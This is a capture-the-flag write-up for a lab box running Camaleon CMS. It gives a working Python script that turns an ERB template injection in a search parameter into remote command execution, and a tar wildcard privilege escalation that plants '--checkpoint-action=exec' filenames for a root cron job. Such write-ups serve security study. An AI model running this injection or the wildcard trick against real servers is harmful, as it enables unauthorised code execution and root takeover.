![cover](images/broodmother/cover.jpg)

## Overview

Broodmother is a medium Linux machine, 50 points, both flags. The box runs a Camaleon CMS site on port 80 with a staff search panel on a second vhost. The path runs through a planted CMS plugin that evaluates ERB in a search parameter, then a tar wildcard trap in a root cron job. Everything is reachable unauthenticated with curl, no interactive shell is needed at any point.

## Recon

Full port scan first:

```bash
$ nmap -Pn -p- --min-rate 2000 -T4 10.10.99.226
PORT   STATE SERVICE
80/tcp open  http
Nmap done: 1 IP address (1 host up) scanned in 38.19 seconds
```

Only port 80 answers on this spawn. The service banner and vhost split come next:

```bash
$ curl -s -i http://10.10.99.226/ | head -12
HTTP/1.1 200 OK
Server: nginx
Content-Type: text/html; charset=utf-8
<title>Broodmother Technologies</title>
$ curl -s -H "Host: panel.broodmother.ulfr" http://10.10.99.226/ | grep -o "<title>[^<]*"
<title>Broodmother Technologies</title>
```

Two vhosts answer on the same IP: the main CMS and the staff panel. Directory hunting on the panel is what surfaced the interesting endpoint:

```bash
$ curl -s -H "Host: panel.broodmother.ulfr" http://10.10.99.226/ajax
(no output, endpoint wants a parameter)
$ curl -s -H "Host: panel.broodmother.ulfr" "http://10.10.99.226/ajax?s=test"
<p>No results found for test</p>
```

![nmap, the two vhosts and the ajax endpoint](images/broodmother/t1_recon.png)

## The vulnerable code

The /ajax route comes from a search plugin planted in the host app, not the stock Camaleon gem. The helper lives at /opt/broodmother/cms/app/apps/plugins/cama_live_search/cama_live_search_helper.rb and the search term is interpolated straight into the render string:

```bash
def cama_live_search_on_ajax(r)
  return unless params[:s].present?

  query = params[:s].to_s
  posts = current_site.the_posts.where("title LIKE ?", "%#{query}%").limit(10)

  items = posts.map do |post|
    "<li><a href='#{post.the_url}'>#{post.title}</a></li>"
  end.join

  if items.present?
    r[:render_text] = "<ul class='search-results'>#{items}</ul><p>#{posts.size} results for #{query}</p>"
  else
    r[:render_text] = "<p>No results found for #{query}</p>"   # the sink
  end
end
```

Camaleon renders that string through its ERB pipeline, so anything between ERB tags in the search term gets evaluated. The endpoint is unauthenticated, which makes the whole box reachable with curl alone.

## Foothold: the arithmetic test

The classic probe settles it. <%= 7*7 %> comes back as 49:

```bash
$ curl -g -H "Host: panel.broodmother.ulfr" "http://10.10.99.226/ajax?s=%3C%25%3D7*7%25%3E"
<p>No results found for 49</p>
```

![the panel evaluating 7 times 7 as 49 in a real browser](images/broodmother/ssti_49_browser.png)

That confirms Ruby ERB execution. The <%= %> form HTML escapes its output, which is why command output through it comes back mangled, but backticks inside the expression still run commands and the result comes back through the same reflection.

## RCE and the user flag

A small wrapper turns that into a one line RCE. The full driver:

```bash
#!/usr/bin/env python3
# erbrce.py - one line RCE through the ERB reflection
import sys, html, urllib.request, urllib.parse

IP = sys.argv[1] if len(sys.argv) > 1 else "10.10.99.226"
cmd = sys.argv[-1]
bt = "%60"
payload = "%3C%25%3D" + bt + urllib.parse.quote(cmd, safe="") + bt + "%25%3E"
url = f"http://{IP}/ajax?s=" + payload
req = urllib.request.Request(url, headers={"Host": "panel.broodmother.ulfr"})
body = urllib.request.urlopen(req, timeout=30).read().decode(errors="replace")
m = body.split("No results found for ", 1)
out = html.unescape(m[1].replace("</p>", "")) if len(m) > 1 else body
print(out)
```

```bash
$ python3 erbrce.py 10.10.99.226 "id; hostname"
uid=1000(camaleon) gid=1000(camaleon) groups=1000(camaleon)
$ python3 erbrce.py 10.10.99.226 "cat /home/camaleon/user.txt"
nestcon{broodmother_user_72c56380322b}
```

![command execution reflected in the browser](images/broodmother/rce_id_browser.png)

## Enumeration: cron, backups, writable directories

As camaleon, the first things to check are the cron table and what the application user can write:

```bash
$ python3 erbrce.py 10.10.99.226 "grep backup /etc/crontab"
*/2 * * * * root /opt/backups/site_backup.sh
$ python3 erbrce.py 10.10.99.226 "cat /opt/backups/site_backup.sh"
#!/bin/bash
cd /opt/broodmother/cms/public/media
tar czf /opt/backups/media_backup.tar.gz *
$ python3 erbrce.py 10.10.99.226 "ls -ld /opt/broodmother/cms/public/media"
drwxr-xr-x camaleon camaleon /opt/broodmother/cms/public/media
```

Root tars the media directory every two minutes with a bare asterisk. The media directory is the CMS upload folder and camaleon can write to it.

## Privilege escalation: the tar wildcard trap

A bare wildcard glob in tar is a well known trap, because tar parses certain filenames as options. Plant two option-looking filenames and a payload script:

```bash
$ cd /opt/broodmother/cms/public/media
$ printf '#!/bin/sh\ncat /root/root.txt > /tmp/rf\nchmod 644 /tmp/rf\n' > x.sh
$ touch -- '--checkpoint=1'
$ touch -- '--checkpoint-action=exec=sh x.sh'
$ ls -la
-rw-r--r-- 1 camaleon camaleon  0 --checkpoint-action=exec=sh x.sh
-rw-r--r-- 1 camaleon camaleon  0 --checkpoint=1
-rw-r--r-- 1 camaleon camaleon 57 x.sh
```

x.sh is my script. When the cron fires, tar hits the file literally named --checkpoint=1, starts printing checkpoints, and at checkpoint one it executes the action from the second planted filename, which runs sh x.sh as root. Two minutes later:

```bash
$ python3 erbrce.py 10.10.99.226 "cat /tmp/rf"
nestcon{broodmother_root_1342b8d94eba}
```

![planting the wildcard filenames and reading the root flag two minutes later](images/broodmother/t3_root.png)

## Flags and cleanup

```bash
user  nestcon{broodmother_user_72c56380322b}
root  nestcon{broodmother_root_1342b8d94eba}
```

Cleanup is deleting the two option-looking filenames and x.sh from the media directory. The whole chain works through the ERB reflection, no shells, no uploaded files by hand, just template evaluation and a cron job that trusts a wildcard.
